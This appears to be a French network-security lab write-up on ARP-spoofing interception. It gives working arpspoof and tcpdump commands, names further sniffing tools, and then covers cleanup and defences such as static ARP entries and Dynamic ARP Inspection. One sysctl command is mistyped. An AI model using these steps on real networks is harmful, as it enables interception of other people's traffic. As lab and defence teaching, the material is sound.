Prérequis : 
- Avoir de la connectivité vers internet

Il faut d'abord capturer l'état initial du réseau (avant l'attaque)

### PC cible IT-01 : 

```
#Voir son addresse MAC
ip addr show eth0 # => output recherché : link/ether xx:xx:xx...

#Pour voir la table ARP
arp -n

#Tester la connectivité
ping 1.1.1.1
```

### PC attaquant RED-01 : 

```
#Voir son addresse mac
ip add show eth0 #eth0 est l'interface de sortie vers le switch

#Voir la table ARP
arp -n

```

### Routeur RT-01 : 

```
show ip arp
```

### Important : 

Noter quelle adresse mac correspond à quelle ip

Dans un fonctionnement standard quel trafic peut être inercepté par un terminal ?
=> broadcast, multicast ou communication destiné à l'hôte.


## ATTAQUE : 

vérifier que RED-01 à le forwarding d'activé : 

```
cat /proc/sys/net/ipv4/ip_forward #output => 1 = activé; 0 = désactivé

#pour l'activer 
sysctl -w net.ipv4_ip_forward=1
```

**Utiliser arpspoof sur RED-01 pour intercepter le trafic entre IT-01 et RT-01 **: 

`arpspoof -i eth0 -t 10.1.0.1 10.1.0.254`

=> on dit à IT-01 qu'on est le routeur (toutes les 2 secondes)

**Maintenant la même chose mais pour le routeur** : 

`arpspoof -i eth0 -t 10.1.0.254 10.1.0.1`

**Capture le traffic de IT-01** : 

`tcpdump -i eth0 -n host 10.1.0.1 -v`

et générer du traffic pour voir.
On peut aussi utiliser Dsniff, filesnarf, webspy, etc.

### Analyse : 

Au dessus c'est avant l'attaque et en dessous, c'est pendant l'attaque.

<img width="643" height="144" alt="Capture d’écran du 2025-11-19 18-22-10" src="https://github.com/user-attachments/assets/785738c0-34d4-440d-aa30-48282165ad4a" />


### Nettoyer toutes les entrées empoisonnées : 

```
arp -d 10.1.0.254 #supprime l'entrée empoisonnée

ou

ip neigh flush all #flush toute la table arp

```

**Sur le routeur **: 

```
clear arp-cache
```

Quel type d'attaque est réalisé ici ? => man in the middle

### Comment se protéger : 

Au niveau hôte, ajouter une entrée statique pour le routeur : 
`sudo arp -s 10.1.0.254 c2:01:48:5d:00:00`



### Si les clients étaient en DHCP (mais ils sont en statique et c'est le sujet du [labo 7 - DHCP snooping DAI](https://github.com/Theo-Cahuzac/Securite-des-reseaux/wiki/L07-%E2%80%90-DHCP-snooping---DAI)) : 
**Dynamic Arp Inspection** : 

- Le switch ne fait pas confiance aux ARP venant des ports utilisateurs.
- Il compare chaque ARP avec une base de confiance, généralement la table du DHCP snooping.
- Si l’ARP est correct → forward
- Si l’ARP est suspect → drop + log

La table DHCP snooping est une base de données interne du switch qui contient toutes les informations fiables sur les machines connectées au réseau via DHCP.
